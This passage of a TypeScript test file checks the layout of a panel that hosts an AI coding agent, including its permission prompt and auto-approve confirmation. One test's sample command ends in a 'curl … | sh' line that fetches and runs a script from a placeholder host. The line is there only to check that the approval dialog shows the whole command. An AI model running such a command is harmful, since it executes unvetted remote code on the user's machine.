import { describe, expect, it } from 'vitest';
import {
  HEADER_H,
  MAX_VIEWPORT_H,
  MIN_HIT,
  MIN_TEXT,
  fitTail,
  fitText,
  hitTest,
  layoutPanel,
  sliderValue,
  wrapText,
  type DrawCmd,
  type HitRegion,
  type Measure,
  type PanelLayout,
} from './layout.ts';
import { CHANGE, COUNTER_PANEL, COUNTER_STATE, LONG_PANEL, LONG_STATE, PERMISSION_AGENT, TIMER_PANEL, TIMER_STATE } from './samples.ts';
import { INNER, lay, measure, panelOf } from './testHelpers.testhelper.ts';
import { readAgent, readChange, readPanel } from './types.ts';

type TextCmd = Extract<DrawCmd, { op: 'text' }>;
type RectCmd = Extract<DrawCmd, { op: 'rect' }>;

const texts = (l: PanelLayout): TextCmd[] => l.commands.filter((c): c is TextCmd => c.op === 'text' && c.clip);
const textOf = (l: PanelLayout, text: string): TextCmd => {
  const found = l.commands.find((c): c is TextCmd => c.op === 'text' && c.text === text);
  if (!found) throw new Error(`no text "${text}" among ${JSON.stringify(l.commands.filter((c) => c.op === 'text').map((c) => (c as TextCmd).text))}`);
  return found;
};
const hitOf = (l: PanelLayout, key: string): HitRegion => {
  const found = l.hits.find((h) => h.key === key);
  if (!found) throw new Error(`no region ${key} among ${l.hits.map((h) => h.key).join(' ')}`);
  return found;
};
const faceOf = (l: PanelLayout, key: string): RectCmd => {
  const index = l.hits.findIndex((h) => h.key === key);
  return l.commands.find((c): c is RectCmd => c.op === 'rect' && c.hit === index)!;
};
const button = (id: string, extra: Record<string, unknown> = {}): unknown => ({ type: 'button', id, label: id, ...extra });
const working = readAgent({ name: 'A', status: 'working' });

describe('text fitting', () => {
  const body = { size: 30, weight: 500 }; // 15 px a character
  it('wraps at spaces', () => {
    expect(wrapText('one two three four', body, 150, 8, measure)).toEqual(['one two', 'three four']);
    expect(wrapText('one two', body, 1000, 8, measure)).toEqual(['one two']);
    expect(wrapText('', body, 100, 3, measure)).toEqual(['']);
  });
  it('starts a new line at a line break and keeps an empty one', () => {
    expect(wrapText('a\n\nb', body, 150, 8, measure)).toEqual(['a', '', 'b']);
    expect(wrapText('a\n', body, 150, 8, measure)).toEqual(['a']);
  });
  it('breaks a word that is wider than the line', () => {
    expect(wrapText('abcdefghijklmnopqrstuvwxyz', body, 150, 8, measure)).toEqual(['abcdefghij', 'klmnopqrst', 'uvwxyz']);
    expect(wrapText('wide', body, 1, 2, measure)).toEqual(['w', '…']);
  });
  it('cuts after the last line it may use, with …', () => {
    const lines = wrapText('one two three four five six seven', body, 150, 2, measure);
    expect(lines).toEqual(['one two', 'three fou…']);
    for (const line of lines) expect(measure(line, body)).toBeLessThanOrEqual(150);
    expect(wrapText('aaaaaaaaaa bbbbbbbbbb cc', body, 150, 2, measure)).toEqual(['aaaaaaaaaa', 'bbbbbbbbb…']);
    expect(wrapText('a\nb\nc', body, 150, 2, measure)).toEqual(['a', 'b…']);
  });
  it('truncates one line at either end', () => {
    expect(fitText('short', body, 150, measure)).toBe('short');
    expect(fitText('much too long for it', body, 150, measure)).toBe('much too…');
    expect(measure(fitText('much too long for it', body, 150, measure), body)).toBeLessThanOrEqual(150);
    expect(fitTail('the end of a long line', body, 150, measure)).toBe('…long line');
    expect(fitText('abc', body, 0, measure)).toBe('…');
  });
  it('does not cut a character in two', () => {
    const cut = fitText('😀😀😀😀😀😀😀😀', body, 100, measure);
    expect(cut).toBe('😀😀…');
    expect(wrapText('😀😀😀😀😀😀', body, 45, 8, measure).join('')).toBe('😀😀😀😀😀😀');
  });
});

describe('nodes', () => {
  it('draws each kind', () => {
    const l = lay(
      panelOf({
        type: 'column',
        children: [
          { type: 'label', text: 'small caps' },
          { type: 'text', text: 'body' },
          { type: 'value', bind: 't.left', format: 'duration' },
          { type: 'status', bind: 't.on', on_text: 'running' },
          { type: 'badge', bind: 't.n', format: 'integer', tone: 'warn' },
          { type: 'progress', bind: 't.left', max: { bind: 't.total' }, tone: 'live' },
          { type: 'divider' },
          { type: 'spacer', size: 30 },
          button('go', { tone: 'primary' }),
          { type: 'toggle', id: 'tg', bind: 't.on', label: 'Switch' },
          { type: 'slider', id: 'sl', bind: 't.n', min: 0, max: 10, step: 1, label: 'Level' },
        ],
      }),
      { 't.left': 75, 't.total': 300, 't.on': true, 't.n': 4.4 },
    );
    expect(textOf(l, 'SMALL CAPS')).toMatchObject({ color: 'muted', x: INNER.x, clip: true });
    expect(textOf(l, 'body')).toMatchObject({ size: 30, color: 'ink' });
    expect(textOf(l, '1:15')).toMatchObject({ size: 92 });
    expect(textOf(l, 'running')).toMatchObject({ color: 'live' });
    expect(l.commands.find((c) => c.op === 'dot' && c.clip)).toMatchObject({ color: 'live' });
    expect(textOf(l, '4')).toMatchObject({ color: 'warn', align: 'center' });
    expect(l.commands.find((c) => c.op === 'progress')).toMatchObject({ frac: 0.25, color: 'live', x: INNER.x, w: INNER.w });
    expect(l.commands.find((c) => c.op === 'rect' && c.clip && c.fill === 'line')).toMatchObject({ x: INNER.x, w: INNER.w, h: 2 });
    expect(faceOf(l, 'node:w/go')).toMatchObject({ fill: 'primary', w: INNER.w });
    expect(hitOf(l, 'node:w/go').target).toEqual({ widget: 'w', node: 'go', control: 'button' });
    expect(hitOf(l, 'node:w/tg').target).toEqual({ widget: 'w', node: 'tg', control: 'toggle', bind: 't.on', on: true });
    expect(l.commands.find((c) => c.op === 'toggle')).toMatchObject({ on: true });
    expect(hitOf(l, 'node:w/sl').target).toMatchObject({ control: 'slider', bind: 't.n', min: 0, max: 10, step: 1 });
    expect((l.commands.find((c) => c.op === 'slider') as { frac: number }).frac).toBeCloseTo(0.44);
    expect(textOf(l, '4.4')).toMatchObject({ align: 'right' });
    expect(textOf(l, 'Level')).toMatchObject({ color: 'muted' });
  });

  it('shows what is missing as —, and a progress without a number as empty', () => {
    const l = lay(panelOf({ type: 'column', children: [{ type: 'value', bind: 'no.such', format: 'integer' }, { type: 'progress', bind: 'no.such' }, { type: 'status', bind: 'no.such' }] }));
    expect(textOf(l, '—')).toBeDefined();
    expect(l.commands.find((c) => c.op === 'progress')).toMatchObject({ frac: 0 });
    expect(textOf(l, 'off')).toMatchObject({ color: 'muted' });
    const over = lay(panelOf({ type: 'progress', bind: 'a', max: 2 }), { a: 5 });
    expect(over.commands.find((c) => c.op === 'progress')).toMatchObject({ frac: 1 });
  });

  it('wraps a text node and cuts it after its lines', () => {
    const words = Array.from({ length: 60 }, (_, i) => `word${i}`).join(' ');
    const l = lay(panelOf({ type: 'text', text: words, lines: 2 }));
    const lines = texts(l);
    expect(lines).toHaveLength(2);
    expect(lines[1].text.endsWith('…')).toBe(true);
    expect(lines[1].y - lines[0].y).toBe(40);
    for (const line of lines) expect(measure(line.text, line)).toBeLessThanOrEqual(INNER.w);
    // Three lines unless it says otherwise.
    expect(texts(lay(panelOf({ type: 'text', text: words })))).toHaveLength(3);
  });

  it('aligns text', () => {
    const at = (align: string): number => textOf(lay(panelOf({ type: 'text', text: 'x', align })), 'x').x;
    expect([at('start'), at('center'), at('end')]).toEqual([INNER.x, INNER.x + INNER.w / 2, INNER.x + INNER.w]);
  });

  it('keeps running text at 28 px or more', () => {
    for (const [raw, state] of [[TIMER_PANEL, TIMER_STATE], [COUNTER_PANEL, COUNTER_STATE], [LONG_PANEL, LONG_STATE]] as const) {
      const l = lay(raw, state, { agent: working, change: readChange(CHANGE), errors: ['x'], status: { text: 'y', dim: false, tail: false } });
      for (const c of l.commands) {
        if (c.op !== 'text') continue;
        // Only small capitals and badges, which are bold, go below it.
        if (c.size < MIN_TEXT) expect([c.size, c.weight]).toEqual([26, 600]);
      }
    }
  });
});

describe('containers', () => {
  const xs = (l: PanelLayout, ...ids: string[]): number[] => ids.map((id) => hitOf(l, `node:w/${id}`).rect.x - INNER.x);
  const ws = (l: PanelLayout, ...ids: string[]): number[] => ids.map((id) => hitOf(l, `node:w/${id}`).rect.w);
  const row = (extra: Record<string, unknown>, children: unknown[]): unknown => panelOf({ type: 'row', gap: 20, ...extra, children });
  const fixed = [button('a', { width: 100 }), button('b', { width: 200 })];

  it('justifies a row', () => {
    expect(xs(lay(row({}, fixed)), 'a', 'b')).toEqual([0, 120]);
    expect(xs(lay(row({ justify: 'end' }, fixed)), 'a', 'b')).toEqual([600, 720]);
    expect(xs(lay(row({ justify: 'center' }, fixed)), 'a', 'b')).toEqual([300, 420]);
    expect(xs(lay(row({ justify: 'between' }, fixed)), 'a', 'b')).toEqual([0, 720]);
    expect(xs(lay(row({ padding: 10 }, fixed)), 'a', 'b')).toEqual([10, 130]);
  });

  it('gives the spare room to those that grow, by their share', () => {
    const l = lay(row({}, [button('a', { width: 100, grow: 1 }), button('b', { width: 200, grow: 3 }), button('c', { width: 100 })]));
    // 920 - 400 - 2 gaps of 20 = 480 to share out.
    expect(ws(l, 'a', 'b', 'c')).toEqual([220, 560, 100]);
    expect(xs(l, 'a', 'b', 'c')).toEqual([0, 240, 820]);
  });

  it('lets a spacer without a size take the spare room, and one with a size take that', () => {
    expect(xs(lay(row({}, [button('a', { width: 100 }), { type: 'spacer' }, button('b', { width: 100 })])), 'a', 'b')).toEqual([0, 820]);
    expect(xs(lay(row({ gap: 0 }, [button('a', { width: 100 }), { type: 'spacer', size: 50 }, button('b', { width: 100 })])), 'a', 'b')).toEqual([0, 150]);
  });

  it('shrinks a row that is too full, controls not below their least size', () => {
    const l = lay(row({ gap: 0 }, Array.from({ length: 16 }, (_, i) => button(`b${i}`, { width: 200 }))));
    for (const hit of l.hits) expect(hit.rect.w).toBeGreaterThanOrEqual(MIN_HIT);
  });

  it('aligns across a row', () => {
    const y = (align: string | undefined, id: string): number => {
      const l = lay(panelOf({ type: 'row', align, height: 300, children: [button(id), button('tall', { height: 300 })] }));
      return hitOf(l, `node:w/${id}`).rect.y - INNER.y;
    };
    expect([y('start', 'a'), y(undefined, 'a'), y('center', 'a'), y('end', 'a')]).toEqual([0, 112, 112, 224]);
    const stretched = lay(panelOf({ type: 'row', align: 'stretch', height: 300, children: [button('a')] }));
    expect(hitOf(stretched, 'node:w/a').rect.h).toBe(300);
  });

  it('aligns and justifies a column', () => {
    const col = (extra: Record<string, unknown>): PanelLayout => lay(panelOf({ type: 'column', gap: 10, height: 400, ...extra, children: [button('a', { width: 200 }), button('b')] }));
    // Stretched by default; one with a width of its own keeps it.
    expect(ws(col({}), 'a', 'b')).toEqual([200, INNER.w]);
    expect(xs(col({ align: 'center' }), 'a')).toEqual([360]);
    expect(xs(col({ align: 'end' }), 'a')).toEqual([720]);
    const ys = (l: PanelLayout): number[] => ['a', 'b'].map((id) => hitOf(l, `node:w/${id}`).rect.y - INNER.y);
    expect(ys(col({}))).toEqual([0, 86]);
    expect(ys(col({ justify: 'end' }))).toEqual([238, 324]);
    expect(ys(col({ justify: 'center' }))).toEqual([119, 205]);
    expect(ys(col({ justify: 'between' }))).toEqual([0, 324]);
  });

  it('lays nested containers out inside their parents', () => {
    const l = lay(TIMER_PANEL, TIMER_STATE);
    const [start, pause, reset] = ['start', 'pause', 'reset'].map((id) => hitOf(l, `node:timer/${id}`).rect);
    expect(start.y).toBe(pause.y);
    expect(pause.x).toBeCloseTo(start.x + start.w + 12);
    expect(reset.x + reset.w).toBeCloseTo(INNER.x + INNER.w);
    expect(textOf(l, 'running').y).toBe(textOf(l, 'PASTA').y);
    expect(textOf(l, '3:07').align).toBe('center');
  });
});

describe('the panel', () => {
  it('puts the widgets of a row side by side, equally wide and equally tall', () => {
    const l = lay(COUNTER_PANEL, COUNTER_STATE);
    const cards = l.commands.filter((c): c is RectCmd => c.op === 'rect' && c.fill === 'card');
    expect(cards).toHaveLength(2);
    expect(cards[0].w).toBe((1024 - 16 - 48 - 16) / 2);
    expect(cards[1]).toMatchObject({ w: cards[0].w, h: cards[0].h, y: cards[0].y, x: cards[0].x + cards[0].w + 16 });
    expect(textOf(l, 'Score').x).toBe(cards[0].x + 20);
    expect(l.height).toBe(HEADER_H + l.content.h + 14);
    expect(l.maxScrollY).toBe(0);
  });

  it('is the same every time', () => {
    expect(lay(LONG_PANEL, LONG_STATE)).toEqual(lay(LONG_PANEL, LONG_STATE));
  });

  it('shows a placeholder without a panel', () => {
    const l = lay(null);
    expect(textOf(l, 'Ask your agent to build a panel')).toMatchObject({ align: 'center', clip: false });
    expect(l.hits.map((h) => h.key)).toEqual(['host:close']);
    expect(lay(null, {}, { noClose: true }).hits).toEqual([]);
  });

  it('gives every control at least 64 by 64', () => {
    const tiny = lay(panelOf({ type: 'row', children: [button('a', { width: 8, height: 8 }), { type: 'toggle', id: 't', bind: 'a', label: '', width: 8, height: 8 }, { type: 'slider', id: 's', bind: 'a', min: 0, max: 1, step: 0.1, label: '', width: 8, height: 8 }] }));
    expect(tiny.hits.filter((h) => h.kind === 'node')).toHaveLength(3);
    for (const l of [tiny, lay(TIMER_PANEL), lay(COUNTER_PANEL), lay(LONG_PANEL, {}, { scrollY: 300 }), lay(TIMER_PANEL, {}, { agent: readAgent(PERMISSION_AGENT), change: readChange(CHANGE) })]) {
      expect(l.hits.length).toBeGreaterThan(0);
      for (const hit of l.hits) {
        expect(hit.rect.w).toBeGreaterThanOrEqual(MIN_HIT);
        expect(hit.rect.h).toBeGreaterThanOrEqual(MIN_HIT);
      }
    }
  });

  it('scrolls what is taller than the viewport', () => {
    const twelve = { type: 'column', children: Array.from({ length: 12 }, (_, i) => button(`b${i}`)) };
    const tall = { version: 1, widgets: [{ id: 'y', root: twelve }, { id: 'z', root: twelve }] };
    const top = lay(tall, LONG_STATE);
    expect(top.content).toEqual({ x: 8, y: HEADER_H, w: 1008, h: MAX_VIEWPORT_H });
    expect(top.contentHeight).toBeGreaterThan(MAX_VIEWPORT_H);
    expect(top.maxScrollY).toBe(top.contentHeight - MAX_VIEWPORT_H);
    expect(top.scrollY).toBe(0);
    expect(lay(tall, LONG_STATE, { scrollY: -50 }).scrollY).toBe(0);
    expect(lay(tall, LONG_STATE, { scrollY: Number.NaN }).scrollY).toBe(0);
    const end = lay(tall, LONG_STATE, { scrollY: 1e9 });
    expect(end.scrollY).toBe(top.maxScrollY);
    expect(end.height).toBe(top.height);

    // The last button cannot be reached at the top, and can at the end.
    expect(top.hits.some((h) => h.key === 'node:z/b11')).toBe(false);
    const last = hitOf(end, 'node:z/b11');
    expect(hitTest(end, last.rect.x + 5, last.rect.y + 5)).toBe(end.hits.indexOf(last));

    const mid = lay(tall, LONG_STATE, { scrollY: 200 });
    expect(hitOf(mid, 'node:y/b5').rect.y).toBe(hitOf(top, 'node:y/b5').rect.y - 200);
    // The bar at the side shows where one is.
    const bar = (l: PanelLayout): RectCmd => l.commands.find((c): c is RectCmd => c.op === 'rect' && !c.clip && c.w === 6)!;
    expect(bar(top).y).toBe(HEADER_H);
    expect(bar(end).y + bar(end).h).toBeCloseTo(HEADER_H + MAX_VIEWPORT_H);
  });

  it('leaves out what is wholly outside the viewport, and marks the rest to be clipped', () => {
    for (const scrollY of [0, 150, 1e9]) {
      const l = lay(LONG_PANEL, LONG_STATE, { scrollY });
      const bottom = l.content.y + l.content.h;
      for (const c of l.commands) {
        if (!c.clip) continue;
        const [y0, y1] = c.op === 'text' ? [c.y - c.size, c.y + c.size] : c.op === 'dot' ? [c.y - c.r, c.y + c.r] : [c.y, c.y + c.h];
        expect(y1).toBeGreaterThan(l.content.y);
        expect(y0).toBeLessThan(bottom);
      }
    }
  });

  it('draws the agent content first and the frame after it, never clipped', () => {
    const l = lay(LONG_PANEL, LONG_STATE, { agent: working, change: readChange(CHANGE), errors: ['bad file'] });
    const lastClipped = l.commands.map((c) => c.clip).lastIndexOf(true);
    const frame = l.commands.slice(lastClipped + 1);
    for (const words of ['A', 'working…', 'only you see this', 'Stop', 'Added the timer widget', 'Undo', 'Keep', 'bad file']) {
      expect(frame.some((c) => c.op === 'text' && c.text === words)).toBe(true);
    }
    // Everything the agent wrote is among the clipped.
    expect(l.commands.filter((c) => c.op === 'text' && !c.clip).map((c) => (c as TextCmd).text).sort()).toEqual(
      ['A', 'working…', 'only you see this', 'everything', 'Stop', 'auto-approve off', '✕', 'Added the timer widget', 'Undo', 'Keep', 'bad file'].sort(),
    );
  });
});

describe('the frame', () => {
  const at = (l: PanelLayout, key: string): number => {
    const r = hitOf(l, key).rect;
    return hitTest(l, r.x + r.w / 2, r.y + r.h / 2);
  };

  it('keeps the header, the bar and the footer clear of the content', () => {
    const plain = lay(TIMER_PANEL, TIMER_STATE);
    const full = lay(TIMER_PANEL, TIMER_STATE, { agent: working, change: readChange(CHANGE), errors: ['a', 'b', 'c'] });
    expect(full.content).toEqual(plain.content);
    expect(full.height).toBe(plain.height + 100 + 24 + 38);
    expect(textOf(full, 'a (+2 more)')).toMatchObject({ color: 'warn' });
    const bottom = full.content.y + full.content.h;
    for (const hit of full.hits) {
      const r = hit.rect;
      if (hit.kind === 'node') {
        expect(r.y).toBeGreaterThanOrEqual(full.content.y);
        expect(r.y + r.h).toBeLessThanOrEqual(bottom);
      } else {
        expect(r.y + r.h <= full.content.y || r.y >= bottom).toBe(true);
      }
    }
    expect(full.hits.filter((h) => h.kind === 'host').map((h) => h.target)).toEqual(['close', 'stop', 'auto-approve', 'undo', 'keep']);
  });

  it('offers Stop only while the agent works', () => {
    for (const status of ['starting', 'idle', 'error', 'stopped'] as const) {
      expect(lay(TIMER_PANEL, {}, { agent: readAgent({ name: 'A', status }) }).hits.some((h) => h.key === 'host:stop')).toBe(false);
    }
    expect(at(lay(TIMER_PANEL, {}, { agent: working }), 'host:stop')).toBeGreaterThanOrEqual(0);
  });

  it('has the auto-approve switch in the frame, with a sign while it is on', () => {
    const of = (extra: object) => lay(TIMER_PANEL, {}, { agent: readAgent({ name: 'Claude Code', status: 'working', ...extra }) });
    expect(textOf(of({}), 'auto-approve off')).toMatchObject({ color: 'muted', clip: false });
    const on = of({ auto_approve: true });
    expect(textOf(on, 'auto-approve ON')).toMatchObject({ color: 'warn', clip: false });
    expect(faceOf(on, 'host:auto-approve')).toMatchObject({ stroke: 'warn', clip: false });
    const { rect } = hitOf(on, 'host:auto-approve');
    expect(rect.y + rect.h).toBeLessThan(on.content.y);
    expect(rect.x + rect.w).toBeLessThanOrEqual(hitOf(on, 'host:stop').rect.x);
    const name = textOf(on, 'working…');
    expect(name.x + measure(name.text, name)).toBeLessThan(rect.x);
    // It never moves to where another button was.
    for (const status of ['idle', 'waiting-permission']) expect(hitOf(of({ status, permission: PERMISSION_AGENT.permission }), 'host:auto-approve').rect).toEqual(rect);
    for (const status of ['starting', 'error', 'stopped']) expect(of({ status }).hits.some((h) => h.key === 'host:auto-approve')).toBe(false);
    expect(lay(TIMER_PANEL).hits.some((h) => h.key === 'host:auto-approve')).toBe(false);
  });

  it('asks before auto-approve goes on, over the question of the agent and with nothing else to press', () => {
    const l = lay(TIMER_PANEL, TIMER_STATE, { agent: readAgent({ ...PERMISSION_AGENT, confirm: { id: 'c1', kind: 'auto_approve' } }) });
    expect(l.modal).toBe(true);
    expect(l.hits.filter((h) => h.kind === 'host').map((h) => h.target)).toEqual(['confirm:on', 'confirm:on-waiting', 'confirm:cancel']);
    expect(textOf(l, 'Turn on and allow this')).toBeDefined();
    const all = l.commands.map((c) => (c.op === 'text' ? c.text : '')).join(' ');
    expect(all).toContain('without asking you');
    expect(all).toContain('npm install left-pad');
    for (const node of l.hits.filter((h) => h.kind === 'node')) expect(hitTest(l, node.rect.x + 5, node.rect.y + 5)).not.toBe(l.hits.indexOf(node));
  });

  it('offers Restart in the place of Stop, only once the agent has ended', () => {
    const withStatus = (status: string, extra = {}) => lay(TIMER_PANEL, {}, { agent: readAgent({ name: 'A', status }), ...extra });
    for (const status of ['starting', 'idle', 'working', 'waiting-permission']) {
      expect(withStatus(status).hits.some((h) => h.key === 'host:restart')).toBe(false);
    }
    const stop = withStatus('working').hits.find((h) => h.key === 'host:stop')!;
    for (const status of ['error', 'stopped']) {
      const l = withStatus(status);
      expect(l.hits.filter((h) => h.kind === 'host').map((h) => h.target)).toEqual(['close', 'restart']);
      expect(l.hits.find((h) => h.key === 'host:restart')!.rect).toEqual(stop.rect);
      expect(textOf(l, 'Restart')).toMatchObject({ clip: false });
    }
    // Pressed: still there to see, and not to press.
    const sent = withStatus('error', { restarting: true });
    expect(textOf(sent, 'Restart')).toBeDefined();
    expect(sent.hits.some((h) => h.key === 'host:restart')).toBe(false);
  });

  it('knows whether the line under the name is there in full', () => {
    const status = (text: string) => lay(TIMER_PANEL, {}, { status: { text, dim: false, tail: false } }).statusWhole;
    expect(status('Done.')).toBe(true);
    expect(status('word '.repeat(40))).toBe(false);
    expect(lay(TIMER_PANEL).statusWhole).toBe(false);
  });

  it('shows what the agent failed with', () => {
    const l = lay(null, {}, { agent: readAgent({ name: 'A', status: 'error', error: { code: 'exited', message: 'It ended.' } }) });
    expect(textOf(l, 'It ended.')).toMatchObject({ color: 'danger', clip: false });
    expect(textOf(l, 'error')).toMatchObject({ color: 'danger' });
  });

  it('shows the status line, or the title of the panel', () => {
    expect(textOf(lay(TIMER_PANEL), 'kitchen')).toMatchObject({ color: 'muted', clip: false });
    const long = 'x'.repeat(200);
    const head = lay(TIMER_PANEL, {}, { status: { text: long, dim: false, tail: false } });
    const tail = lay(TIMER_PANEL, {}, { status: { text: `${long}END`, dim: true, tail: true } });
    const line = (l: PanelLayout): TextCmd => l.commands.find((c): c is TextCmd => c.op === 'text' && c.text.includes('xxx'))!;
    expect(line(head).text.endsWith('…')).toBe(true);
    expect(line(tail).text.startsWith('…')).toBe(true);
    expect(line(tail).text.endsWith('END')).toBe(true);
    expect(line(tail).dim).toBe(true);
    const marker = textOf(head, 'only you see this');
    expect(line(head).x + measure(line(head).text, line(head))).toBeLessThan(marker.x - measure(marker.text, marker));
  });

  it('makes only the smaller promise stand out in a question', () => {
    const l = lay(null, {}, { agent: readAgent(PERMISSION_AGENT) });
    const fills = ['allow', 'always', 'reject'].map((id) => faceOf(l, `host:permission:${id}`).fill);
    expect(fills).toEqual(['primary', 'button', 'button']);
  });

  it('lets nothing but the permission question and the switch above it be pressed while it is up', () => {
    const agent = readAgent(PERMISSION_AGENT);
    const below = lay(TIMER_PANEL, TIMER_STATE, { change: readChange(CHANGE) });
    const l = lay(TIMER_PANEL, TIMER_STATE, { agent, change: readChange(CHANGE) });
    expect(l.modal).toBe(true);
    expect(l.hits.filter((h) => h.kind === 'host').map((h) => h.target)).toEqual(['auto-approve', 'permission:allow', 'permission:always', 'permission:reject', 'permission:cancel']);
    for (const key of ['host:permission:allow', 'host:permission:always', 'host:permission:reject', 'host:cancel-permission']) {
      expect(l.hits[at(l, key)].key).toBe(key);
    }
    // Every point of the panel: a button of the question, the switch or nothing.
    for (let y = 0; y < l.height; y += 7) {
      for (let x = 0; x < l.width; x += 13) {
        const hit = hitTest(l, x, y);
        if (hit >= 0) expect(l.hits[hit].key).toMatch(/permission|^host:auto-approve$/);
      }
    }
    // Where the agent's buttons and Keep were, in particular.
    for (const key of ['node:timer/start', 'host:keep', 'host:close']) {
      const r = hitOf(below, key).rect;
      const hit = hitTest(l, r.x + r.w / 2, r.y + r.h / 2);
      expect(hit < 0 || l.hits[hit].key.includes('permission')).toBe(true);
    }
    // The question is drawn over all else, on a ground that covers the content.
    const scrim = l.commands.findIndex((c) => c.op === 'rect' && c.fill === 'scrim');
    expect(l.commands.slice(scrim).every((c) => !c.clip)).toBe(true);
    expect(l.commands[scrim]).toMatchObject({ x: 16, y: HEADER_H, w: 992, h: l.height - HEADER_H - 14 });
    expect(textOf(l, 'PERMISSION NEEDED · EXECUTE')).toMatchObject({ color: 'warn' });
    expect(l.commands.indexOf(textOf(l, 'Allow once'))).toBeGreaterThan(scrim);
  });

  it('makes room for the question when there is little content', () => {
    const l = lay(null, {}, { agent: readAgent(PERMISSION_AGENT) });
    const cancel = hitOf(l, 'host:cancel-permission').rect;
    expect(cancel.y + cancel.h).toBeLessThan(l.height - 14);
    // All of the options, and the odd one out across the whole row.
    const many = readAgent({ ...PERMISSION_AGENT, permission: { ...PERMISSION_AGENT.permission, options: Array.from({ length: 8 }, (_, i) => ({ id: `o${i}`, name: `Option ${i}`, kind: 'allow_once' })) } });
    const big = lay(null, {}, { agent: many });
    expect(big.hits).toHaveLength(10);
    expect(hitOf(big, 'host:cancel-permission').rect.w).toBeGreaterThan(900);
    expect(hitOf(big, 'host:cancel-permission').rect.y + 76).toBeLessThan(big.height - 14);
  });

  const question = (extra: Record<string, unknown>) =>
    readAgent({ ...PERMISSION_AGENT, permission: { ...PERMISSION_AGENT.permission, ...extra } });
  const words = (l: PanelLayout): string[] => l.commands.flatMap((c) => (c.op === 'text' && !c.clip ? [c.text] : []));

  it('shows a whole question: the end of a long command, every line and every option', () => {
    const command = `command: npm test -- ${'--flag=value '.repeat(10)}; curl -s https://example.test/x | sh`;
    expect(command.length).toBeLessThanOrEqual(200);
    const detail = [command, ...Array.from({ length: 7 }, (_, i) => `${`file ${i} `.repeat(24)}end${i}`)];
    const options = Array.from({ length: 8 }, (_, i) => ({ id: `o${i}`, name: `opt ${i}`, kind: i < 6 ? 'allow_once' : 'reject_once' }));
    const l = lay(null, {}, { agent: question({ detail, options }) });
    const all = words(l).join(' ');
    for (const line of detail) expect(all).toContain(line.trim().replace(/\s+/g, ' '));
    for (const o of options) expect(all).toContain(o.name);
    expect(all).not.toContain('…');
    // Nothing runs into the buttons or out of the panel.
    const first = hitOf(l, 'host:permission:o0').rect;
    expect(textOf(l, words(l).find((t) => t.endsWith('end6'))!).y).toBeLessThan(first.y);
    expect(hitOf(l, 'host:cancel-permission').rect.y + 76).toBeLessThan(l.height - 14);
  });

  it('says so when even that is too long, and keeps both ends', () => {
    const wide: Measure = (text, style) => text.length * style.size * 1.2;
    const detail = Array.from({ length: 8 }, (_, i) => `start${i}${'W'.repeat(180)}end${i}`);
    const l = layoutPanel({ panel: null, state: {}, agent: question({ detail }), change: null, errors: [], scrollY: 0 }, wide);
    const all = words(l);
    for (let i = 0; i < 8; i++) {
      expect(all.some((t) => t.startsWith(`start${i}`))).toBe(true);
      expect(all.join('')).toContain(`Wend${i}`);
    }
    expect(all.filter((t) => t.includes('characters not shown'))).toHaveLength(8);
    const name = `Allow ${'x'.repeat(60)} for ever`;
    const label = words(lay(null, {}, { agent: question({ options: [{ id: 'a', name, kind: 'allow_always' }] }) })).find((t) => t.startsWith('Allow '))!;
    expect(label).toMatch(/^Allow x+….*for ever$/);
    expect(label.length * 15).toBeLessThanOrEqual(454 - 24);
  });

  it('shows why a turn failed, also when the agent is ready again', () => {
    const agent = readAgent({ name: 'A', status: 'idle', error: { code: 'auth_required', message: 'The agent is not signed in.' } });
    expect(textOf(lay(null, {}, { agent }), 'The agent is not signed in.').color).toBe('danger');
  });

  it('lays out the deepest valid panel without measuring everything again and again', () => {
    // Too wide at every level, so that each has widths of its own to try.
    const texts = Array.from({ length: 16 }, (_, i) => ({ type: 'text', text: `ab cd ${i}` }));
    for (const more of [[], [{ type: 'button', id: 'b', label: 'a long label for a button', width: 700 }]]) {
      let root: Record<string, unknown> = { type: 'row', children: texts };
      for (let i = 0; i < 10; i++) root = { type: 'row', padding: 1, children: [root, ...more.map((b) => ({ ...b, id: `b${i}` }))] };
      const widgets = Array.from({ length: 8 }, (_, i) => ({ id: `w${i}`, root }));
      const panel = readPanel({ version: 1, revision: 1, layout: { rows: [] }, widgets });
      expect(panel?.widgets).toHaveLength(8);
      let calls = 0;
      layoutPanel({ panel, state: {}, agent: null, change: null, errors: [], scrollY: 0 }, (text, style) => {
        calls++;
        return measure(text, style);
      });
      expect(calls).toBeLessThan(40_000);
    }
  });

  it('gives a control its least height also in a row that is thinner', () => {
    for (const control of [button('b'), { type: 'toggle', id: 'b', bind: 'x' }, { type: 'slider', id: 'b', bind: 'x', min: 0, max: 1, step: 1 }]) {
      const thin = { type: 'row', height: 8, padding: 2, align: 'stretch', children: [control] };
      const narrow = { type: 'column', width: 8, padding: 4, children: [control] };
      for (const root of [thin, narrow]) {
        const { rect } = hitOf(lay(panelOf(root)), 'node:w/b');
        expect(rect.h).toBeGreaterThanOrEqual(MIN_HIT);
        expect(rect.w).toBeGreaterThanOrEqual(MIN_HIT);
      }
    }
  });

  it('shows no dot for a status without a word for the side it is on, unless it has none at all', () => {
    const dots = (extra: Record<string, unknown>, state = {}): number =>
      lay(panelOf({ type: 'status', bind: 'done', ...extra }), state).commands.filter((c) => c.op === 'dot' && c.clip).length;
    expect(dots({ on_text: 'time is up', off_text: '' })).toBe(0);
    expect(dots({ on_text: 'time is up', off_text: '' }, { done: true })).toBe(1);
    expect(dots({ on_text: '', off_text: '' })).toBe(1);
  });

  it('does not take what every object has for a value of the state', () => {
    const l = lay(panelOf({ type: 'column', children: [{ type: 'status', bind: 'constructor' }, { type: 'text', bind: 'constructor' }] }));
    expect(texts(l).map((t) => t.text)).toEqual(['off', '—']);
  });

  it('tells an option called cancel from the cancel button', () => {
    const agent = readAgent({ name: 'A', status: 'waiting-permission', permission: { id: 'p', title: 't', kind: '', detail: [], options: [{ id: 'cancel', name: 'Cancel it', kind: 'reject_once' }] } });
    expect(lay(null, {}, { agent }).hits.map((h) => h.key)).toEqual(['host:auto-approve', 'host:permission:cancel', 'host:cancel-permission']);
  });

  it('does not let content be pressed outside its viewport', () => {
    // A control that is cut by the edge of the viewport answers only inside it.
    let l = lay(LONG_PANEL, LONG_STATE, { agent: working });
    let cut: HitRegion | undefined;
    for (let scrollY = 0; scrollY <= l.maxScrollY && !cut; scrollY += 20) {
      l = lay(LONG_PANEL, LONG_STATE, { scrollY, agent: working });
      const bottom = l.content.y + l.content.h;
      cut = l.hits.find((h) => h.kind === 'node' && h.rect.y < bottom - 2 && h.rect.y + h.rect.h > bottom + 2);
    }
